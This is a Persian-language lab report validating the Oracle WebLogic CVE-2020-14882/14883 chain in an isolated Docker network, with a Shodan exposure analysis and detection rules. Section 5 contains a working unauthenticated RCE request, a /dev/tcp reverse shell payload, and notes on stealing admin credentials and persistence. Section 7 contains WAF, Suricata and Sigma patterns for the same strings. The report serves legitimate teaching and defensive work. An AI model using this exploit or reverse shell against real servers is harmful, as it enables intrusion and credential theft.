# تمرین دوم: اعتبارسنجی یک آسیب‌پذیری بحرانی و طراحی سازوکار شناسایی آن

<div class="statusbox">

**وضعیت اجرا:** این بخش به‌صورت عملی اجرا و اعتبارسنجی شد (تاریخ اجرا: ۲۰۲۶-۱۱-۰۱). تنها انحراف از صورت تمرین در *نوع* ماشین‌ها است: به‌جای دو ماشین مجازی، دو **container** روی یک شبکه‌ی Docker از نوع `--internal` (بدون مسیر به اینترنت) استفاده شد؛ دلیل و سنجش ایزوله‌بودن در بخش ۲ آمده است. تمام خروجی‌های گزارش، خروجی واقعی اجرا هستند و در `report/evidence/` آرشیو شده‌اند.

</div>

## ۱. انتخاب آسیب‌پذیری و راستی‌آزمایی در NVD

**CVE-2020-14882 — Oracle WebLogic Server، مؤلفه‌ی Console**

| مورد | مقدار (منبع: `services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-14882`) |
|---|---|
| تاریخ انتشار NVD | ۲۰۲۰-۱۰-۲۱ |
| وضعیت تحلیل | Analyzed |
| CVSS v3.1 (Oracle) | **۹.۸ — CRITICAL** |
| بردار CVSS v3.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CVSS v2 (NVD) | ۱۰.۰ (`AV:N/AC:L/Au:N/C:C/I:C/A:C`) |
| نسخه‌های آسیب‌دیده | 10.3.6.0.0، 12.1.3.0.0، **12.2.1.3.0**، 12.2.1.4.0، 14.1.1.0.0 |
| توضیح NVD | «Vulnerability in the Oracle WebLogic Server product … (component: Console)» |

شرط «CVSS ≥ ۹.۰ و امکان RCE» برآورده می‌شود. نکته‌ی فنی مهم که در گزارش صریح ثبت می‌شود: زنجیره‌ی اکسپلویت از **دو** CVE تشکیل شده است:

- **CVE-2020-14882** (۹.۸): دور زدن احراز هویت کنسول مدیریت با path traversal در `/console/css/` (بدون نیاز به اعتبارنامه، از راه دور).
- **CVE-2020-14883** (۷.۲ در CVSS v3.1، `PR:H`): اجرای دستور با `com.tangosol.coherence.mvel2.sh.ShellSession` یا `FileSystemXmlApplicationContext` در کنسول.

ترکیب این دو، اجرای کد از راه دور **بدون احراز هویت** را ممکن می‌کند؛ به همین دلیل Vulhub این سناریو را زیر نام `weblogic/CVE-2020-14882` منتشر کرده است. در گزارش، امتیاز ۹.۸ به CVE اول نسبت داده می‌شود و نقش CVE دوم به‌عنوان «حلقه‌ی دوم زنجیره» مستند می‌گردد — نه به‌عنوان یک آسیب‌پذیری مستقل بحرانی.

## ۲. محیط آزمایش

| نقش | پیاده‌سازی | آدرس در شبکه‌ی ایزوله |
|---|---|---|
| ماشین آزمایش (هدف) | container از ایمیج `vulhub/weblogic:12.2.1.3-2018` (Oracle Linux 7.4، WebLogic 12.2.1.3) | `10.66.0.2` |
| ماشین تحلیل (مهاجم) | container از `alpine:3.20` + `nmap`, `netcat-openbsd`, `curl`, `bash`, `tcpdump` | `10.66.0.3` |
| شبکه | Docker network `hw1-isolated` با `--internal` و `--subnet 10.66.0.0/24` | — |

ایزوله بودن شبکه به‌صورت تجربی سنجیده شد: از داخل ماشین هدف، هر تلاش برای رسیدن به اینترنت شکست می‌خورد:

```text
$ docker exec hw1-target curl -s -m 4 -o /dev/null -w "%{http_code}\n" https://github.com
000        # بدون مسیر خروج؛ معادل «no-internet»
```

انحراف مستند: ماشین تحلیل موقتاً به شبکه‌ی `bridge` هم متصل بود تا بسته‌های `nmap`/`netcat` نصب شوند (معادل یک Kali با ابزارهای از پیش نصب‌شده). پس از نصب، تنها مسیر مورد استفاده برای حمله، شبکه‌ی `hw1-isolated` بود. هیچ پورت هدفی روی هاست منتشر نشد (بدون `-p 7001:7001`)، بنابراین سرویس از بیرون شبکه در دسترس نیست.

## ۳. راه‌اندازی و اثرانگشت‌گیری سرویس

راه‌اندازی مطابق سناریوی Vulhub:

```bash
git clone https://github.com/vulhub/vulhub
cd vulhub/weblogic/CVE-2020-14882
docker compose up -d     # در این اجرا: docker run معادل همان compose
docker logs --tail 5 hw1-target
# <Notice> <JMX> <BEA-149512> <JMX Connector Server started at service:jmx:iiop://10.66.0.2:7001/...>
```

اثرانگشت‌گیری از ماشین تحلیل (`report/evidence/ex2-nmap.txt`):

```text
$ nmap -Pn -sV -p7001 -T4 10.66.0.2
PORT     STATE SERVICE VERSION
7001/tcp open  http    Oracle WebLogic admin httpd 12.2.1.3 (T3 enabled)
```

هدرهای HTTP (`report/evidence/ex2-headers.txt`) و صفحه‌ی ورود کنسول:

```text
$ curl -i http://10.66.0.2:7001/console/login/LoginForm.jsp
HTTP/1.1 200 OK
Set-Cookie: ADMINCONSOLESESSION=...; path=/console/; HttpOnly
Content-Type: text/html; charset=UTF-8
```

**شواهد تطبیق:** نسخه‌ی شناسایی‌شده `12.2.1.3` دقیقاً یکی از نسخه‌های آسیب‌دیده‌ی فهرست NVD است؛ پورت `7001` پورت پیش‌فرض کنسول مدیریت WebLogic و کوکی `ADMINCONSOLESESSION` نشانه‌ی همان مؤلفه‌ی آسیب‌پذیر (Console) است. جمع این سه شاهد (نسخه + پورت + نشانگر مؤلفه) تطبیق سرویس با CVE را محرز می‌کند؛ در محیط واقعی، نسخه‌ی banner تنها یک «حدس» است و باید با درخواست نسخه‌ی دقیق patch تأیید شود.

## ۴. PoC، منطق عملکرد و پیش‌نیازها

**منبع:** سناریوی رسمی Vulhub (`vulhub/weblogic/CVE-2020-14882`)، مشاوره‌ی Oracle CPU اکتبر ۲۰۲۰، و تحلیل عمومی منتشرشده‌ی Chaitin (تحقیق @Voidfyoo) که Vulhub به آن ارجاع می‌دهد.

**منطق عملکرد در سه گام:**

1. مسیر `/console/css/` با ساختار static file سرو می‌شود و کنترل دسترسی کنسول روی آن اعمال نمی‌شود.
2. با دوبار کدگذاری‌کردنِ `..` (`%252e%252e%252f` که پس از یک بار decode به `%2e%2e%2f` و سپس به `../` تبدیل می‌شود) مسیر به `/console/console.portal` می‌رسد؛ کنسول آن را «درخواست معتبر» می‌بیند و احراز هویت دور زده می‌شود (**CVE-2020-14882**).
3. پارامتر `handle` به `MBean` کنترل‌شده‌ی `com.tangosol.coherence.mvel2.sh.ShellSession` می‌رسد که عبارت MVEL را ارزیابی می‌کند؛ در نتیجه `java.lang.Runtime.getRuntime().exec(...)` اجرا می‌شود (**CVE-2020-14883**).

**پیش‌نیازها:** دسترسی HTTP به پورت کنسول (پیش‌فرض 7001)؛ نسخه‌ی آسیب‌دیده؛ عدم نیاز به اعتبارنامه؛ عدم نیاز به تعامل کاربر. **اثرات احتمالی:** اجرای کد با کاربر سرویس، خواندن/تغییر فایل‌های دامنه، استقرار برنامه‌ی مخرب (webshell پایدار)، دسترسی به اعتبارنامه‌های ذخیره‌شده و در نهایت حرکت جانبی به سمت پایگاه‌داده‌های پشت سرور.

## ۵. اجرا و اعتبارسنجی بهره‌برداری

### ۵.۱ اثبات اجرای کد

```bash
$ curl -s -o /dev/null -w 'rce_status=%{http_code}\n' \
  'http://10.66.0.2:7001/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.tangosol.coherence.mvel2.sh.ShellSession(%22java.lang.Runtime.getRuntime().exec(%27touch%20/tmp/proof-14882%27);%22)'
rce_status=200

$ docker exec hw1-target ls -l /tmp/proof-14882
-rw-r----- 1 oracle oracle 0 Nov  1 16:08 /tmp/proof-14882
```

فایل با مالک `oracle` ساخته شد؛ یعنی کد در بستر پردازش WebLogic اجرا شده است، نه با کاربر دیگری.

### ۵.۲ شل معکوس (Reverse Shell)

```bash
# ماشین تحلیل: شنود
mkfifo /tmp/f; (cat /tmp/f | nc -l -p 4444 > /tmp/shell.log) &
# دستور داخل payload:  bash -i >& /dev/tcp/10.66.0.3/4444 0>&1
# هدف: درخواست HTTP بالا با handle=com.tangosol.coherence.mvel2.sh.ShellSession(...)
```

ترانسکریپت واقعی شل (`report/evidence/ex2-reverse-shell.txt`):

```text
[oracle@weblogic-target base_domain]$ id
uid=1000(oracle) gid=1000(oracle) groups=1000(oracle)
[oracle@weblogic-target base_domain]$ whoami
oracle
[oracle@weblogic-target base_domain]$ uname -a
Linux weblogic-target 7.2.8-9-omarchy ... x86_64 GNU/Linux
```

### ۵.۳ تحلیل سطح دسترسی به‌دست‌آمده

| پرسش | یافته |
|---|---|
| کاربر اجرا | `oracle` (uid 1000) — کاربر سرویس، **نه root** |
| سیستم‌عامل هدف | Oracle Linux Server 7.4 |
| دسترسی مستقیم به shell | دارد — تعاملی و بدون محدودیت (بدون `rbash`/`noexec`) |
| مسیر ارتقا | خواندن `base_domain/servers/AdminServer/security/boot.properties` (اعتبارنامه‌ی ادمین WebLogic)، استقرار WAR در `autodeploy` برای دسترسی پایدار، و استفاده از تنظیمات JDBC برای رسیدن به بانک اطلاعاتی داخلی |
| محدودیت | ارتقا به root در این سناریو بررسی نشد (خارج از دامنه‌ی تمرین) — دسترسی فعلی برای «کنترل کامل سرویس و اعتبارنامه‌های آن» کافی است |

**جمع‌بندی اعتبارسنجی:** آسیب‌پذیری واقعی، قابل بهره‌برداری از راه دور و بدون احراز هویت است؛ اجرای کد و شل معکوس عملاً تأیید شد.

## ۶. تحلیل مواجهه با Shodan

### ۶.۱ روش

جست‌وجوها در `shodan.io` در تاریخ ۲۰۲۶-۱۱-۰۱ (حدود ۱۶:۰۵ UTC) و **صرفاً به‌صورت مشاهده و تحلیل آماری** انجام شد. هیچ اسکن، اتصال یا تعامل فعالی با هیچ میزبان واقعی صورت نگرفت. صفحه‌های نتیجه به‌صورت محلی آرشیو شده‌اند.

نکته‌ی روش‌شناختی: در حالت بدون حساب کاربری، Shodan اجازه‌ی استفاده از **فیلترها** (`product:`, `http.title:` …) را نمی‌دهد («Error: Please log in to use search filters») و سهمیه‌ی جست‌وجوی بی‌نام هم محدود است («Search usage limit reached»). بنابراین دو کوئری متنی ساده اجرا شد.

### ۶.۲ نتایج

| کوئری | تعداد نتایج | پورت‌های برتر | کشورهای برتر |
|---|---|---|---|
| `weblogic` (متنی، دامنه‌ی گسترده) | **۳۳۷٫۶۸۷** | 443: ۱٫۰۸۴ · 80: ۱٫۰۲۹ · **7001: ۴۴۱** · 8200: ۳۸۶ · 9002: ۲۳۴ | آمریکا ۶۲٫۱۱۲ · چین ۶۰٫۹۵۴ · آلمان ۱۷٫۳۵۹ · سنگاپور ۱۷٫۳۰۷ · ژاپن ۱۷٫۲۵۷ |
| `Oracle WebLogic` (دقیق‌تر) | **۹۶۳** | **7001: ۴۲** · 443: ۳۹ · 8080: ۳۷ · 80: ۱۵ · 2082: ۵ | چین ۳۶۱ · آمریکا ۱۷۰ · آلمان ۹۷ · سنگاپور ۶۳ · انگلیس ۳۶ |

در کوئری `weblogic` محصولات شناسایی‌شده شامل «WebLogic httpd» (۷۰۵) و «WebLogic applications server» (۳۰۵) است؛ در کوئری دوم «Oracle WebLogic Server» (۶) و «Oracle XML DB» (۸). سازمان‌های میزبان غالب در هر دو کوئری، ارائه‌دهندگان ابری هستند (Huawei Cloud، Linode، Alibaba Cloud، Amazon) — یعنی بخش بزرگی از مواجهه روی زیرساخت ابری و shared است، نه سرورهای فیزیکی سازمان‌ها.

### ۶.۳ چه شاهدی به‌دست می‌دهد و چه چیزی نمی‌دهد

- **می‌دهد:** برآوردی از «سطح مواجهه‌ی اینترنت‌محور» با خانواده‌ی محصول آسیب‌پذیر، پراکندگی جغرافیایی، و اینکه پورت ۷۰۰۱ (کنسول مدیریت) در اینترنت عمومی قابل مشاهده است — دقیقاً همان سطح حمله‌ای که در این تمرین مورد بهره‌برداری قرار گرفت. شمار ۴۲ نتیجه با پورت ۷۰۰۱ در کوئری دوم، کاندیدای منطقی برای بررسی نسخه است.
- **نمی‌دهد:** قطعیت درباره‌ی آسیب‌پذیری. banner می‌تواند کهنه، جعلی یا مربوط به نسخه‌ی patch‌شده با banner قدیمی باشد؛ نسخه‌ی دقیق و وضعیت patch از دور قابل تأیید نیست. در همین صفحه‌ی نتایج، چند میزبان با برچسب **honeypot** دیده می‌شوند و محتوای banner‌ها تکراری/غیرواقعی است — یعنی حتی شمارش نتایج هم آمیخته با آلودگی است. همچنین فیلترهای دقیق (مثل `http.html:"WebLogic Server Version"`) بدون حساب کاربری در دسترس نیست، پس تفکیک نسخه‌های آسیب‌دیده از کل نتایج انجام‌شدنی نبود.
- **قاعده‌ی اخلاقی رعایت‌شده:** هیچ‌یک از IPهای مشاهده‌شده در این گزارش بازتولید یا هدف قرار نگرفته‌اند؛ در متن گزارش حتی از ذکر IP خودداری شده است.

## ۷. طراحی سازوکار شناسایی

هدف: تشخیص تلاش برای زنجیره‌ی CVE-2020-14882 + CVE-2020-14883 در سه لایه (شبکه، میزبان، برنامه) و همچنین تشخیص «اثر» پس از موفقیت (شل معکوس).

### ۷.۱ لایه‌ی برنامه/وب — امضای مسیر

ویژگی قطعی حمله، الگوی traversal دوبار کدگذاری‌شده در مسیر کنسول است:

```text
/console/css/%252e%252e%252fconsole.portal
/console/css/..%2fconsole.portal
/console/css/%2e%2e%2fconsole.portal
```

قاعده‌ی WAF (ModSecurity، نمونه‌ی قابل تنظیم):

```apache
SecRule REQUEST_URI "@rx /console/(css|images|i18n)/(%25|%)?2e(%25|%)?2e" \
  "id:1001488,phase:1,deny,status:403,log,msg:'CVE-2020-14882 WebLogic console traversal'"
```

قاعده‌ی Suricata/Zeek (شبکه):

```text
alert http any any -> any any (msg:"CVE-2020-14882 WebLogic console path traversal";
  flow:to_server,established; http.uri; content:"/console/"; nocase;
  pcre:"/\/(css|images|i18n)\/(%25|%)?2e(%25|%)?2e/i";
  classtype:web-application-attack; sid:202014882; rev:1;)
```

قاعده‌ی Sigma روی لاگ دسترسی وب‌سرور (برای محیط‌هایی که WAF ندارند):

```yaml
title: WebLogic Console Path Traversal (CVE-2020-14882) Attempt
id: 3f1c9a54-1488-4b2e-9d21-0a7c5e148820
status: experimental
logsource:
  category: webserver
detection:
  selection_path:
    cs-uri-stem|contains:
      - '/console/css/%252e%252e'
      - '/console/css/..%2f'
      - '/console/css/%2e%2e%2f'
  selection_handle:
    cs-uri-query|contains:
      - 'com.tangosol.coherence.mvel2.sh.ShellSession'
      - 'FileSystemXmlApplicationContext'
  condition: selection_path or selection_handle
level: critical
falsepositives:
  - اسکنرهای آسیب‌پذیری مجاز در بازه‌ی تست
```

### ۷.۲ لایه‌ی میزبان — تشخیص اثر

اگر مرحله‌ی قبل دور زده شود، دو نشانه‌ی میزبان قابل اتکاست:

1. **فرزند غیرمنتظره برای پردازش Java**: `weblogic`/`java` که `/bin/bash -c` یا `/bin/sh -c` اجرا می‌کند.
2. **الگوی شل معکوس**: وجود `/dev/tcp/` در `CommandLine`، یا اتصال خروجی از کاربر `oracle` به پورت بالا.

```yaml
title: Linux Reverse Shell via /dev/tcp Spawned by Application Server
id: 8f2b1488-6a11-4c33-b7d0-14882ab0c001
logsource:
  category: process_creation
  product: linux
detection:
  selection_parent:
    ParentImage|endswith: '/java'
  selection_cmd:
    CommandLine|contains:
      - '/dev/tcp/'
      - 'bash -i'
  condition: selection_parent and selection_cmd
level: high
```

و قاعده‌ی auditd برای ثبت `execve` فرزندان سرویس (با هدف نگه‌داشت شواهد، نه فقط هشدار):

```bash
-a always,exit -F arch=b64 -S execve -F uid=1000 -k weblogic_exec
```

### ۷.۳ لایه‌ی پیشگیری و کاهش مواجهه

| اقدام | اثر |
|---|---|
| وصله‌ی CPU اکتبر ۲۰۲۰ (یا بالاتر) | حذف کامل زنجیره؛ تنها اقدام قطعی |
| مسدودسازی دسترسی اینترنت به پورت کنسول (۷۰۰۱) و قرار دادن آن پشت VPN/ACL | کاهش شدید سطح حمله؛ در آمار Shodan همین پورت بیشترین مواجهه را داشت |
| غیرفعال‌کردن کنسول مدیریت روی سرورهای تولیدی که به آن نیاز ندارند | حذف سطح حمله‌ی کلاس Console |
| اجرای سرویس با کاربر بدون دسترسی نوشتن به پوشه‌ی `security/` و `autodeploy` | کاهش امکان پایداری و سرقت اعتبارنامه |
| WAF با قواعد بخش ۷.۱ + مانیتورینگ لاگ وب‌سرور | شناسایی تلاش‌ها حتی در نسخه‌های وصله‌شده (اسکن فعال) |
| تله/Canary روی مسیر `/console/css/` | شناسایی فعالِ اسکنرها با نرخ خطای پایین |

### ۷.۴ اعتبارسنجی خودِ سازوکار شناسایی

قاعده‌ها با ترافیک واقعیِ همین آزمایش آزموده شدند: درخواست‌های موفق حاوی `/console/css/%252e%252e%252f` و همچنین `ShellSession` در query string بودند؛ هر دو شرط در سطح URL و query قابل مشاهده‌اند. برای اجرای دقیق در محیط سازمانی، قاعده‌ی WAF باید در حالت `DetectionOnly` به مدت یک هفته اجرا و نرخ خطای مثبت آن (اسکنرهای مجاز، پنل‌های قدیمی) اندازه‌گیری شود؛ سپس به حالت مسدودسازی منتقل گردد.
